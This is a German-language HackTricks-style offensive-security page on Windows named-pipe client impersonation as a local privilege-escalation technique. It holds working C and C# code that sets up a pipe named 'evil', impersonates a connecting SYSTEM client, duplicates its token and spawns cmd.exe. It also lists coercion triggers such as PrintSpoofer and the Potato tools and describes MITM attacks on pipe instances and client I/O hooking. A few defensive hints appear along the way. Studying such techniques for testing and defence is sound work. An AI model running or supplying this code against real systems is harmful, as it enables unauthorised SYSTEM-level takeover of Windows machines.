# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Identitätsübernahme durch Named-Pipe-Clients

{{#include ../../banners/hacktricks-training.md}}

Die Identitätsübernahme eines Named-Pipe-Clients ist eine lokale Technik zur Rechteausweitung, mit der ein Named-Pipe-Serverthread den Sicherheitskontext eines Clients annehmen kann, der eine Verbindung zu ihm herstellt. In der Praxis kann ein Angreifer, der Code mit SeImpersonatePrivilege ausführen kann, einen privilegierten Client (z. B. einen SYSTEM-Dienst) dazu bringen, sich mit einer vom Angreifer kontrollierten Pipe zu verbinden und ImpersonateNamedPipeClient aufzurufen, das resultierende Token in ein primäres Token zu duplizieren und einen Prozess als Client zu starten (häufig NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Diese Seite konzentriert sich auf die Kerntechnik. End-to-End-Exploit-Ketten, mit denen SYSTEM dazu gebracht wird, sich mit Ihrer Pipe zu verbinden, finden Sie auf den unten referenzierten Seiten zur Potato-Familie.

## <span class="translation-source-anchor" id="tldr"></span>Kurzfassung
- Eine Named Pipe erstellen: \\.\pipe\<random> und auf eine Verbindung warten.
- Eine privilegierte Komponente dazu bringen, eine Verbindung herzustellen (Spooler/DCOM/EFSRPC usw.).
- Mindestens eine Nachricht aus der Pipe lesen und dann ImpersonateNamedPipeClient aufrufen.
- Das Impersonation-Token des aktuellen Threads öffnen, DuplicateTokenEx(TokenPrimary) aufrufen und mit CreateProcessWithTokenW/CreateProcessAsUser einen SYSTEM-Prozess starten.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Voraussetzungen und wichtige APIs
- Typischerweise benötigte Berechtigungen des aufrufenden Prozesses/Threads:
  - SeImpersonatePrivilege, um einen verbundenen Client erfolgreich zu impersonieren und CreateProcessWithTokenW zu verwenden.
  - Alternativ können Sie nach der Impersonation von SYSTEM CreateProcessAsUser verwenden. Dafür sind möglicherweise SeAssignPrimaryTokenPrivilege und SeIncreaseQuotaPrivilege erforderlich (diese sind erfüllt, wenn Sie SYSTEM impersonieren).
- Verwendete Kern-APIs:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (vor der Impersonation muss mindestens eine Nachricht gelesen werden)
  - ImpersonateNamedPipeClient und RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW oder CreateProcessAsUser
- Impersonation-Ebene: Damit lokal sinnvolle Aktionen ausgeführt werden können, muss der Client SecurityImpersonation zulassen (Standard bei vielen lokalen RPC-/Named-Pipe-Clients). Clients können dies beim Öffnen der Pipe mit SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION einschränken.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Minimaler Win32-Ablauf (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Wenn ImpersonateNamedPipeClient ERROR_CANNOT_IMPERSONATE (1368) zurückgibt, stellen Sie sicher, dass Sie zuerst aus der Pipe gelesen haben und der Client die Impersonation nicht auf die Ebene Identification beschränkt hat.
- Verwenden Sie vorzugsweise DuplicateTokenEx mit SecurityImpersonation und TokenPrimary, um ein für die Prozesserstellung geeignetes primäres Token zu erstellen.

## <span class="translation-source-anchor" id="net-quick-example"></span>Kurzes .NET-Beispiel
In .NET kann NamedPipeServerStream mithilfe von RunAsClient eine Identitätsübernahme durchführen. Sobald die Identität übernommen wurde, duplizieren Sie das Thread-Token und erstellen einen Prozess.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Gängige Auslöser/Methoden, um SYSTEM zur Verbindung mit Ihrer Pipe zu bewegen
Mit diesen Techniken können Sie privilegierte Dienste dazu bringen, sich mit Ihrer Named Pipe zu verbinden, sodass Sie ihre Identität übernehmen können:
- RPC-Auslöser des Druckwarteschlangendiensts (PrintSpoofer)
- Varianten mit DCOM-Aktivierung/NTLM-Reflexion (RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC-Pipes (EfsPotato/SharpEfsPotato)

Detaillierte Informationen zur Verwendung und Kompatibilität finden Sie hier:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Wenn Sie nur ein vollständiges Beispiel zum Erstellen der Pipe und zur Identitätsübernahme benötigen, um über einen Dienstauslöser einen SYSTEM-Prozess zu starten, siehe:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Missbrauch von Named-Pipe-IPC und MITM (ACLs, Wettläufe um die erste Instanz, Client-Hooking)

Wenn ein privilegierter Dienst und ein Prozess mit niedrigen Berechtigungen über `\\.\pipe\...` kommunizieren, behandeln Sie die Pipe wie jede andere nicht vertrauenswürdige IPC-Grenze. Neben der klassischen serverseitigen Identitätsübernahme können schwache Pipe-ACLs, unsichere Erstellungsflags und Vertrauensentscheidungen auf der Clientseite allesamt als lokale Privilegienausweitungsprimitive dienen.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Zuerst mögliche Pipes auflisten
- Pipes schnell über PowerShell auflisten: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` ist hilfreich, um die Anzahl der Instanzen und Pipes mit nur einer Instanz zu erkennen.
- Bevorzugt Namen, die von Diensten unter `SYSTEM` verwendet werden, insbesondere von Hilfsprogrammen, Updatern, Startern und UI-Brokern.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM über freizügige DACLs und zusätzliche Pipe-Instanzen
- Jeder Prozess, der mit einem privilegierten Server kommunizieren kann, kann dessen Protokoll bereits fuzz testen und nach privilegierten Verben suchen.<sup>[[7]](#references)</sup>
- Interessanter ist der Fall, in dem die DACL `FILE_GENERIC_WRITE`/`GENERIC_WRITE` für das Pipe-Objekt gewährt. Bei Named Pipes schließt dies implizit `FILE_CREATE_PIPE_INSTANCE` ein (`FILE_APPEND_DATA` verwendet dasselbe Bit), sodass ein Angreifer eine weitere Serverinstanz mit demselben Namen erstellen kann.
- Da Instanzen in FIFO-Reihenfolge zugeordnet werden, können sich vom Angreifer erstellte und legitime Instanzen abwechseln: Erstellen Sie mit `CreateNamedPipe` eine manipulierte Instanz, öffnen Sie dann denselben Pipe-Namen mit `CreateFile` und warten Sie, bis ein echter Client bei der manipulierten Serverinstanz landet.
- Ergebnis: Privilegierte IPC beobachten, verändern, weiterleiten oder desynchronisieren, ohne den ursprünglichen Serverprozess übernehmen zu müssen.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Wettlauf um die erste Instanz bei Pipe-Sicherheitsbeschreibungen
- `lpSecurityAttributes` legt die DACL nur fest, wenn die erste Instanz eines Pipe-Namens erstellt wird.<sup>[[4]](#references)[[7]](#references)</sup>
- Wenn ein privilegierter Dienst spät startet und `FILE_FLAG_FIRST_PIPE_INSTANCE` nicht verwendet, kann ein Angreifer den Pipe-Namen mit einer freizügigen DACL vorab erstellen und den Dienst anschließend weitere Instanzen im vom Angreifer gewählten Sicherheitskontext erstellen lassen.
- Dadurch wird der Dienststart zu einem Wettlauf: Wer die erste Instanz gewinnt, kann sich anschließend mit der geschwächten ACL verbinden oder spätere Clients per MITM angreifen.
- Eine Schutzmaßnahme für Verteidiger und ein wichtiger Prüfpunkt für Angreifer: Prüfen Sie, ob `CreateNamedPipe(..., dwOpenMode, ...)` `FILE_FLAG_FIRST_PIPE_INSTANCE` enthält. Falls nicht, testen Sie, ob sich die Pipe vor dem Start des Dienstes erstellen lässt.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID- und Signaturprüfungen sind eine Härtungsmaßnahme, keine Sicherheitsgrenze
- Manche Produkte versuchen, den Zugriff einzuschränken, indem sie `GetNamedPipeClientProcessId`, den Pfad zum Prozessabbild oder den Authenticode-Signierer des verbindenden Clients prüfen.<sup>[[7]](#references)</sup>
- Das hilft nur, bis Sie sich in den legitimen Client einschleusen: Sobald Sie sich im vertrauenswürdigen Prozess befinden, erben Sie genau den PID-, Abbild- und Signaturkontext, den der Server erwartet.
- Bei Desktop-Apps mit getrennten Prozessen ist es oft einfacher, den Prozess mit der Benutzeroberfläche bzw. den Hilfsprozess mit niedrigen Privilegien zu instrumentieren, als den `SYSTEM`-Dienst direkt anzugreifen.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Den Client entsprechend seinem E/A-Modell hooken
- Synchrone E/A: `NtWriteFile` vor dem Systemaufruf abfangen, bevor dieser den Puffer verarbeitet, und `NtReadFile` nach der Rückkehr prüfen bzw. patchen.<sup>[[7]](#references)</sup>
- Überlappende E/A: Das in `NtReadFile` beobachtete `OVERLAPPED`/`IoStatusBlock` speichern und anschließend den Puffer prüfen, sobald `GetOverlappedResult` oder der entsprechende Wait-Vorgang abgeschlossen ist.
- Completion-Ports: `GetQueuedCompletionStatus` erreicht `NtRemoveIoCompletion`; der zurückgegebene `ApcContext` verweist auf die `OVERLAPPED`-Struktur des ursprünglichen Lesevorgangs. Anhand dieser lässt sich der inzwischen gefüllte Puffer finden.
- Completion-Routinen (`ReadFileEx`): Der Completion-Callback wird als APC zugestellt. Wenn Sie zurückgegebene Daten manipulieren oder synthetische Antworten einschleusen möchten, hooken Sie die tatsächliche Completion-Routine. Für eine benutzerdefinierte Einschleusung verwenden Sie einen `QueueUserAPC`-Dispatcher mit einem Argument, der die drei erwarteten Argumente der Routine rekonstruiert.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Hinweise zu Tools
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) leitet Named-Pipe-Datenverkehr über eine injizierte Hilfs-DLL weiter und bietet einen Burp-ähnlichen Arbeitsablauf zum Bearbeiten und erneuten Abspielen.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) basiert auf Frida und konzentriert sich auf Hooks für `NtReadFile`/`NtWriteFile` sowie die oben genannten asynchronen Abläufe und Completion-Punkte. Anschließend wird der Datenverkehr an einen WebSocket-gestützten Arbeitsablauf zur Bearbeitung weitergeleitet.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Betriebliche Aspekte
- Named Pipes haben eine geringe Latenz; längere Pausen beim Bearbeiten von Puffern können instabile Dienste blockieren.<sup>[[7]](#references)</sup>
- Clients, die überlappende E/A, Completion-Ports oder APCs verwenden, benötigen andere Hooks als einfache Umleitungen von `ReadFile`/`WriteFile`.
- Das Einschleusen in den vertrauenswürdigen Client ist auffällig und sollte im Allgemeinen der Exploit-Entwicklung, der Protokollanalyse oder dem Fuzzing in einer lokalen Testumgebung vorbehalten bleiben.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Fehlerbehebung und Fallstricke
- Sie müssen mindestens eine Nachricht aus der Pipe lesen, bevor Sie ImpersonateNamedPipeClient aufrufen. Andernfalls erhalten Sie ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Wenn der Client eine Verbindung mit SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION herstellt, kann der Server keine vollständige Identitätsübernahme durchführen. Prüfen Sie die Impersonation-Stufe des Tokens mit GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW erfordert SeImpersonatePrivilege für den aufrufenden Prozess. Falls der Aufruf mit ERROR_PRIVILEGE_NOT_HELD (1314) fehlschlägt, verwenden Sie CreateProcessAsUser, nachdem Sie bereits die Identität von SYSTEM angenommen haben.
- Stellen Sie bei der Härtung sicher, dass der Sicherheitsdeskriptor Ihrer Pipe dem Zieldienst eine Verbindung erlaubt. Standardmäßig richtet sich der Zugriff auf Pipes unter \\.\pipe nach der DACL des Servers.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Windows: Dokumentation zu ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Privilegienausweitung über Windows-Named-Pipes](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: Sicherheit und Zugriffsrechte für Named Pipes](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe-Funktion](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: Named-Pipe-Server mit Abschlussroutinen](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – ein Proxy-Tool für Windows-Named-Pipes](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Hooking von Windows-Named-Pipes](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
